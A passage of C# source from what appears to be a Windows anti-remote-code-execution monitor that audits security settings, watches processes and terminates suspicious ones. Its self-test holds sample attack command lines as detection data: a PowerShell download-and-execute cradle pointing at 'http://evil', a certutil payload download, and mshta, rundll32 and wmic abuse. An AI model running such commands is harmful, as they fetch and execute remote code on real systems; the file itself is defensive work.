                    using (RegistryKey key = Registry.LocalMachine.OpenSubKey(path))
                    {
                        if (key == null) continue;
                        foreach (string name in key.GetValueNames())
                        {
                            if (!seen.Add(name.ToLowerInvariant())) continue;
                            object raw = key.GetValue(name);
                            if (raw == null) continue;
                            string value = raw.ToString();
                            if (value == "1") block++;
                            else if (value == "2") audit++;
                        }
                    }
                }
                catch (Exception ex) { Debug("CountAsr: " + ex.Message); }
            }
        }

        static bool AmsiEnabled()
        {
            try
            {
                if (!File.Exists(Path.Combine(Environment.SystemDirectory, "amsi.dll"))) return false;

                
                
                RegistryKey[] keys =
                {
                    Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows Script\Settings"),
                    Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Microsoft\Windows Script\Settings")
                };
                try
                {
                    foreach (RegistryKey key in keys)
                    {
                        if (key == null) continue;
                        object v = key.GetValue("AmsiEnable");
                        if (v != null && Convert.ToInt32(v) == 0) return false;
                    }
                }
                finally
                {
                    foreach (RegistryKey key in keys) if (key != null) key.Dispose();
                }
                return true;
            }
            catch (Exception ex) { Debug("AmsiEnabled: " + ex.Message); return false; }
        }

        static bool DefenderRtpEnabled()
        {
            try
            {
                using (RegistryKey key = Registry.LocalMachine.OpenSubKey(
                    @"SOFTWARE\Microsoft\Windows Defender\Real-Time Protection"))
                {
                    if (key != null)
                    {
                        object v = key.GetValue("DisableRealtimeMonitoring");
                        if (v != null && Convert.ToInt32(v) != 0) return false;
                    }
                }
                using (RegistryKey key = Registry.LocalMachine.OpenSubKey(
                    @"SOFTWARE\Policies\Microsoft\Windows Defender"))
                {
                    if (key != null)
                    {
                        object v = key.GetValue("DisableAntiSpyware");
                        if (v != null && Convert.ToInt32(v) != 0) return false;
                    }
                }
                return true;
            }
            catch (Exception ex) { Debug("DefenderRtp: " + ex.Message); return false; }
        }

        static bool WdacPresent()
        {
            try
            {
                if (File.Exists(Path.Combine(Environment.SystemDirectory,
                    @"CodeIntegrity\SiPolicy.p7b"))) return true;
                string dir = Path.Combine(Environment.SystemDirectory,
                    @"CodeIntegrity\CiPolicies\Active");
                return Directory.Exists(dir) && Directory.GetFiles(dir, "*.cip").Length > 0;
            }
            catch (Exception) { return false; }
        }

        static string SysmonState()
        {
            string[] names = { "Sysmon64", "Sysmon" };
            foreach (string n in names)
            {
                try
                {
                    using (ServiceController c = new ServiceController(n))
                        return c.Status.ToString();
                }
                catch (Exception) { }
            }
            return "missing";
        }

        static void AppendPosture(string line)
        {
            lock (LogLock)
            {
                try
                {
                    string path = Path.Combine(DataDir, "posture.log");
                    try
                    {
                        FileInfo fi = new FileInfo(path);
                        if (fi.Exists && fi.Length > 1024 * 1024)
                            File.Move(path, path + ".1");
                    }
                    catch (Exception) { }

                    StringBuilder sb = new StringBuilder();
                    sb.Append(DateTime.UtcNow.ToString("o")).Append(' ').Append(line)
                      .Append(Environment.NewLine);
                    File.AppendAllText(path, sb.ToString(), Encoding.UTF8);
                }
                catch (Exception ex) { Debug("AppendPosture: " + ex.Message); }
            }
        }

        static void RunMonitor()
        {
            
            
            if (_serviceMode)
            {
                try { Console.SetOut(TextWriter.Null); } catch (Exception) { }
                try { Console.SetError(TextWriter.Null); } catch (Exception) { }
            }

            SecureDataDir();
            LoadAllowlist();
            StartAllowlistWatcher();
            LoadLastLogHash();
            BuildProtectedPids();
            VerifySelfIntegrity();
            EnsurePowerShellLogging();
            DisableQuickEdit();
            LockSelfExe();
            _sblWasEnabled = IsSblEnabled();

            PrintIdentity();
            string mode = _dryRun ? "DRY RUN (no termination)" : (_active ? "ACTIVE RESPONSE" : "DETECTION ONLY");
            Console.WriteLine("  Mode: " + mode + (_strict ? " + STRICT (allowlist ignored)" : "") +
                              (_allowCriticalKill ? " + CRITICAL-ACTION" : ""));
            Console.WriteLine("  Data: " + DataDir);
            Console.WriteLine("  Log:  " + LogPath);
            RunPostureAudit(false);
            Console.WriteLine("  Press Ctrl+C to stop.\n");

            if (!_serviceMode)
            {
                Console.CancelKeyPress += delegate(object sender, ConsoleCancelEventArgs e)
                {
                    e.Cancel = true;
                    _stop = true;
                };
            }

            StartProcessWatcher();
            StartScriptWatcher();
            StartSysmonWatcher();
            StartNetworkMonitor();
            StartModuleMonitor();
            Console.WriteLine("  New candidates are suspended while rules run, then resumed.");
            Console.WriteLine("  Egress/module watchers only follow processes that already scored.");
            Console.WriteLine("  Fallback scan: every 30 s (processes that predate monitoring)\n");

            DateTime nextFallback = DateTime.UtcNow.AddSeconds(5);
            DateTime nextHealth = DateTime.UtcNow.AddSeconds(30);
            DateTime nextPosture = DateTime.UtcNow.AddMinutes(5);
            while (!_stop)
            {
                if (DateTime.UtcNow >= nextFallback)
                {
                    FallbackScan();
                    nextFallback = DateTime.UtcNow.AddSeconds(30);
                }
                if (DateTime.UtcNow >= nextHealth)
                {
                    CheckSelfIntegrity();
                    CheckSblStillEnabled();
                    nextHealth = DateTime.UtcNow.AddSeconds(30);
                }
                if (DateTime.UtcNow >= nextPosture)
                {
                    RunPostureAudit(true);
                    nextPosture = DateTime.UtcNow.AddMinutes(5);
                }
                System.Threading.Thread.Sleep(200);
            }

            if (_procWatcher != null)
            {
                try { _procWatcher.Stop(); _procWatcher.Dispose(); }
                catch (Exception ex) { Debug("StopProcWatcher: " + ex.Message); }
            }
            if (_traceWatcher != null)
            {
                try { _traceWatcher.Stop(); _traceWatcher.Dispose(); }
                catch (Exception ex) { Debug("StopTraceWatcher: " + ex.Message); }
            }
            if (_scriptWatcher != null)
            {
                try { _scriptWatcher.Enabled = false; _scriptWatcher.Dispose(); }
                catch (Exception ex) { Debug("StopScriptWatcher: " + ex.Message); }
            }
            if (_sysmonWatcher != null)
            {
                try { _sysmonWatcher.Enabled = false; _sysmonWatcher.Dispose(); }
                catch (Exception ex) { Debug("StopSysmonWatcher: " + ex.Message); }
            }
            if (_allowlistWatcher != null)
            {
                try { _allowlistWatcher.EnableRaisingEvents = false; _allowlistWatcher.Dispose(); }
                catch (Exception ex) { Debug("StopAllowlistWatcher: " + ex.Message); }
            }
            try { if (_netThread != null) _netThread.Join(3000); }
            catch (Exception ex) { Debug("StopNetThread: " + ex.Message); }
            try { if (_moduleThread != null) _moduleThread.Join(3000); }
            catch (Exception ex) { Debug("StopModuleThread: " + ex.Message); }

            Console.WriteLine("\n  Stopped. Alerts: " + _alerts + " | Terminated: " + _terminated);
        }

        static void SelfTest()
        {
            string enc = Convert.ToBase64String(
                Encoding.Unicode.GetBytes("IEX (New-Object Net.WebClient).DownloadString('http://evil')"));
            string[] samples =
            {
                "powershell.exe -nop -w hidden -enc " + enc,
                "powershell.exe -c \"IEX (New-Object Net.WebClient).DownloadString('http://evil')\"",
                "\"C:\\Windows\\System32\\certutil.exe\" -urlcache -split -f http://evil/x.exe x.exe",
                "powershell.exe -e " + enc,
                "powershell.exe -version 2 -c whoami",
                "mshta.exe javascript:document.write(1)",
                "rundll32.exe javascript:\"x\"",
                "wmic.exe process call create \"cmd.exe /c calc\"",
                "cmd.exe /c echo hello",
                "powershell.exe -c Get-Date",
            };
            Console.WriteLine("  Self-test (expected: first 8 hit, last 2 clean):");
            foreach (string sample in samples)
            {
                string name =
                    sample.IndexOf("certutil", StringComparison.OrdinalIgnoreCase) >= 0 ? "certutil.exe" :
                    sample.IndexOf("mshta", StringComparison.OrdinalIgnoreCase) >= 0 ? "mshta.exe" :
                    sample.IndexOf("rundll32", StringComparison.OrdinalIgnoreCase) >= 0 ? "rundll32.exe" :
                    sample.IndexOf("wmic", StringComparison.OrdinalIgnoreCase) >= 0 ? "wmic.exe" :
                    sample.IndexOf("powershell", StringComparison.OrdinalIgnoreCase) >= 0 ? "powershell.exe" : "cmd.exe";
                Verdict v = Evaluate(name, sample, "", "process_create", name, "");
                Console.WriteLine("  score=" + v.Score.ToString().PadLeft(2) + " high=" + (v.High ? "Y" : "n") +
                                  " rules=" + (v.Rules.Length == 0 ? "-" : v.Rules) +
                                  " | " + sample.Substring(0, Math.Min(72, sample.Length)));
            }
        }

        static void PrintBanner(bool animate)
        {
            string art = @"
                                                 ::
                                                .==:
                                               .===+:
                                               ====++
                                              ======+*
                                             ========+*
                                            =++======+++
                                           -+++++++++=++=
                                          :+++++++++++++*=
                                         .+++++++++++++++*=
                                        .+++++++++++++++++*+
                                       :+++++++++++++++++++*+
                                      :++++++++++++++++++++**+
                                      :+++++++++++++++++++++**=
                                        .++++++++++++++++++++**+
                                   :*++    +++++++++++++++++++***
                                  =+++++*+:  :+++++++++++++++++***
                                 =+++++++++++*: =+++++++++++++++**+.
                                =***++++++++++++*+++++++++++++++++**.
                               =*********++++++++++++++++++++++++++*#.
                              *******************+++++++++++++++++++**-
                             **************************+*****++++++++**=
                           .+**************+++====================+++++#=
                          .**********++=================================+=
                         :#******+=======================================++
                        =****+=============================================+
                       +*++====================++++++========================.
                      -======================-        :======================+.
                     +====================+.             =====================+:
                   .+====================-                -=====================-
                  :======================                  :======================
                 :+====================+                    -====================+=
                -+====================+.                     +=====================+
               +======================+                      -+============:-++=====+.
              +======================+-                      .+=============++-  .:=+=:
            :========================+-                      .+===================.   .:
           :+==========================                      :+====================+=:
          -===========================+                      -+=======================+-
         ========================++=:                          :-++=======================-
       .=================++=-.                                        .:=++=================.
      .+===============:                                                    :===============+.
     :+=========+=.                                                              .=+=========+-
    =======+=-.                                                                      .-=+=======
   =====+-                                                                                -+=====
  =++:                                                                                        :++=
 =                                                                                                =

Anti RCE | By ShayTan
discord.gg/d2pMGTZ5TY
";
            const ConsoleColor color = ConsoleColor.DarkBlue;

            if (!animate)
            {
                SafeClear();
                SetColor(color);
                Console.WriteLine(art);
                ResetColor();
                return;
            }

            // 10-second dark-blue zoom in/out on the attached ASCII design.
            SafeClear();
            SetColor(color);
            System.Diagnostics.Stopwatch sw = System.Diagnostics.Stopwatch.StartNew();
            while (sw.Elapsed.TotalSeconds < 10.0)
            {
                double t = sw.Elapsed.TotalSeconds / 10.0;
                double tri = t < 0.5 ? t * 2.0 : (1.0 - t) * 2.0; // 0->1->0
                double zoom = 0.55 + tri * 0.45;                   // zoom out->in->out
                SafeClear();
                SetColor(color);
                Console.Write(RenderZoom(art, zoom));
                System.Threading.Thread.Sleep(50);
            }

            SafeClear();
            SetColor(color);
            Console.WriteLine(art);
            ResetColor();
        }

        // ASCII-art zoom: nearest-neighbor scale horizontally + vertically.
        static string RenderZoom(string art, double zoom)
        {
            string[] lines = art.Replace("\r\n", "\n").Split('\n');
            int maxW = 0;
            foreach (string l in lines) if (l.Length > maxW) maxW = l.Length;
            if (maxW == 0) return art;
            if (zoom <= 0) zoom = 0.1;

            int outW = Math.Max(1, (int)Math.Round(maxW * zoom));
            int outH = Math.Max(1, (int)Math.Round(lines.Length * zoom));
            System.Text.StringBuilder sb = new System.Text.StringBuilder();
            for (int y = 0; y < outH; y++)
            {
                int srcY = Math.Min(lines.Length - 1, (int)(y / zoom));
                string src = srcY >= 0 && srcY < lines.Length ? lines[srcY] : "";
                for (int x = 0; x < outW; x++)
                {
                    int srcX = Math.Min(maxW - 1, (int)(x / zoom));
                    char c = srcX < src.Length ? src[srcX] : ' ';
                    sb.Append(c);
                }
                sb.Append('\n');
            }
            return sb.ToString();
        }
        static void SafeClear()
        {
            try { Console.Clear(); }
            catch (Exception ex) { Debug("Console.Clear: " + ex.Message); }
        }

        static void Debug(string message)
        {
            try
            {
                lock (DebugLock)
                {
                    try
                    {
                        FileInfo fi = new FileInfo(DebugLogPath);
                        if (fi.Exists && fi.Length > 5L * 1024 * 1024)
                        {
                            string old = DebugLogPath + ".1";
                            if (File.Exists(old)) File.Delete(old);
                            File.Move(DebugLogPath, old);
                        }
                    }
                    catch (Exception) { }

                    File.AppendAllText(DebugLogPath,
                        DateTime.UtcNow.ToString("o") + " " + message + Environment.NewLine,
                        Encoding.UTF8);
                }
            }
            catch (Exception) { }
        }
    }
}









